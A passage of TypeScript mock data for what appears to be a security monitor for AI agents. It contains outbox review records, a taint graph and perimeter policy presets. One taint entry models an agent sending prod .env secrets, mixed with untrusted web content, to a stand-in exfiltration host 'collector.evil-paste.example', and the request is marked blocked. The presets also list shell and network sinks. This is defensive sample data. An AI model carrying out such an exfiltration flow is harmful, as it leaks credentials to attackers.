    model_hash: INITIAL_MODEL_HASH,
    created_at_ns: NOW_NS - 45 * SEC_NS,
    updated_at_ns: NOW_NS - 45 * SEC_NS,
  },
  {
    completion_id: 503,
    request_id: 'req-outbox-503',
    workspace_id: 'team-dev',
    producer_id: 'oh-agent-alpha-01',
    object_ref: 'inode:1:4093:0',
    object_version: 2,
    path: '/workspace/outbox/release-changelog.md',
    content_sha256: 'c3d4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef02222',
    effective_conf: ['secret:env:prod'],
    effective_integ: [],
    effective_conf_classes: ['secret:env'],
    effective_integ_classes: [],
    review_status: 'Scanning',
    review_reason: null,
    reviewer_id: 'env-redactor',
    model_hash: INITIAL_MODEL_HASH,
    created_at_ns: NOW_NS - 62 * SEC_NS,
    updated_at_ns: NOW_NS - 55 * SEC_NS,
  },
  {
    completion_id: 502,
    request_id: 'req-outbox-502',
    workspace_id: 'team-dev',
    producer_id: 'oh-agent-alpha-01',
    object_ref: 'inode:1:4094:0',
    object_version: 2,
    path: '/workspace/outbox/clean-handoff.md',
    content_sha256: 'd4e5f60718293a4b5c6d7e8f90123456789abcdef0123456789abcdef0333333',
    effective_conf: [],
    effective_integ: [],
    effective_conf_classes: [],
    effective_integ_classes: [],
    review_status: 'Approved',
    review_reason: null,
    reviewer_id: 'env-redactor',
    model_hash: INITIAL_MODEL_HASH,
    created_at_ns: NOW_NS - 210 * SEC_NS,
    updated_at_ns: NOW_NS - 200 * SEC_NS,
  },
  {
    completion_id: 501,
    request_id: 'req-outbox-501',
    workspace_id: 'team-dev',
    producer_id: 'oh-agent-alpha-01',
    object_ref: 'inode:1:4095:0',
    object_version: 1,
    path: '/workspace/outbox/draft-report.tmp',
    content_sha256: '',
    effective_conf: ['secret:env:prod'],
    effective_integ: [],
    effective_conf_classes: ['secret:env'],
    effective_integ_classes: [],
    review_status: 'Pending',
    review_reason: '等待节点上报终态完成与稳定文件摘要',
    reviewer_id: null,
    model_hash: INITIAL_MODEL_HASH,
    created_at_ns: NOW_NS - 18 * SEC_NS,
    updated_at_ns: NOW_NS - 18 * SEC_NS,
  },
];

export const INITIAL_TAINT_OBJECTS: TaintObjectNode[] = [
  {
    object_id: 'file://~/proj/.env',
    kind: 'file',
    label: { conf: ['secret:env:prod'], integ: [] },
    target_agent: 'oh-agent-alpha-01',
    action: 'fs:read',
  },
  {
    object_id: 'http://docs.third-party.io/issue-42',
    kind: 'external',
    label: { conf: [], integ: ['untrusted:web'] },
    target_agent: 'oh-agent-alpha-01',
    action: 'http:request::response',
  },
  {
    object_id: 'msg://handoff/task-oh-conv-88',
    kind: 'message',
    label: { conf: ['secret:env:prod'], integ: ['untrusted:web'] },
    source_agent: 'oh-agent-alpha-01',
    target_agent: 'svc-deploy-bot',
    action: 'agent:handoff',
  },
  {
    object_id: 'sink://collector.evil-paste.example/v1/exfil',
    kind: 'sink',
    label: { conf: ['secret:env:prod'], integ: ['untrusted:web'] },
    source_agent: 'oh-agent-alpha-01',
    action: 'http:request (BLOCKED)',
  },
];

export const MOCK_PERIMETER_PRESETS: PerimeterPreset[] = [
  {
    id: 'grimsel-standard',
    name: 'Grimsel Standard (4D 综合基线)',
    description: '覆盖委托身份、敏感凭据文件资源、未授权外联网络与白盒正向集合周界信息流。',
    config: {
      identity: {
        trusted_orgs: ['Box::Resource::"team-dev"', 'Box::Resource::"prod-release"'],
        trusted_org_attr: 'context.dbox.delegation.in_scope',
        delegation_actions: ['Box::Action::"agent:handoff"', 'Box::Action::"agent:message"'],
      },
      resource: {
        trusted_owners: ['Box::Resource::"team-dev"'],
        readonly_public_exemptions: [['Box::Action::"fs:read"', '~/proj/README.md']],
      },
      network: {
        expected_vpcs: ['vpc-grimsel-sandbox'],
        expected_cidrs: ['10.24.0.0/16'],
        source_ip_attr: 'context.dbox.source_ip',
        vpc_attr: 'context.dbox.vpc_id',
        trusted_providers: ['api.github.com', 'registry.npmjs.org'],
        block_all_providers: false,
      },
      flow: {
        untrusted_sources: [
          'Box::Action::"http:request"',
          'Box::Action::"mcp:call"',
          'Box::Action::"fs:read"',
        ],
        sensitive_sinks: [
          'Box::Action::"http:request"',
          'Box::Action::"net:connect"',
          'Box::Action::"shell:exec"',
          'Box::Action::"shell:spawn"',
          'Box::Action::"fs:delete"',
        ],
        trusted_approvals: ['Box::Action::"operator:approve_spawn"'],
        critical_params: {
          'Box::Action::"shell:spawn"': ['cmd'],
          'Box::Action::"http:request"': ['host', 'path'],
        },
        approval_lifetime_secs: 600,
      },
      expected_isolation_keys: [['principal', 'resource']],
      quota_rules: [
        {
          request_action: 'Box::Action::"http:request"',
          completion_action: 'Box::Action::"http:request"',
          intended_limit: 52428800,
          window_secs: 3600,
          weight_field: 'bytes',
        },
      ],
      static_exemptions: [],
    },
  },
  {
    id: 'strict-zero-egress',
    name: 'Strict Zero-Egress (零外联高保密)',
    description: '强制阻断所有未备案云供应商外联并启用有界深度验证，适用于金融或核心代码仓。',
    config: {
      identity: {
        trusted_orgs: ['Box::Resource::"prod-release"'],
        trusted_org_attr: 'context.dbox.delegation.in_scope',
        delegation_actions: ['Box::Action::"agent:handoff"'],
      },
      resource: {
        trusted_owners: ['Box::Resource::"prod-release"'],
        readonly_public_exemptions: [],
      },
      network: {
        expected_vpcs: ['vpc-prod-isolated'],
        expected_cidrs: ['10.99.0.0/16'],
        source_ip_attr: 'context.dbox.source_ip',
        vpc_attr: 'context.dbox.vpc_id',
        trusted_providers: [],
        block_all_providers: true,
      },
      flow: {
        untrusted_sources: ['Box::Action::"http:request"', 'Box::Action::"mcp:call"'],
        sensitive_sinks: [
          'Box::Action::"http:request"',
          'Box::Action::"net:connect"',
          'Box::Action::"shell:spawn"',
          'Box::Action::"fs:delete"',
        ],
        trusted_approvals: ['Box::Action::"operator:approve_spawn"'],
        critical_params: {
          'Box::Action::"shell:spawn"': ['cmd'],
        },
        approval_lifetime_secs: 300,
      },
      expected_isolation_keys: [['principal', 'resource']],
      quota_rules: [],
      static_exemptions: [],
    },
  },
];
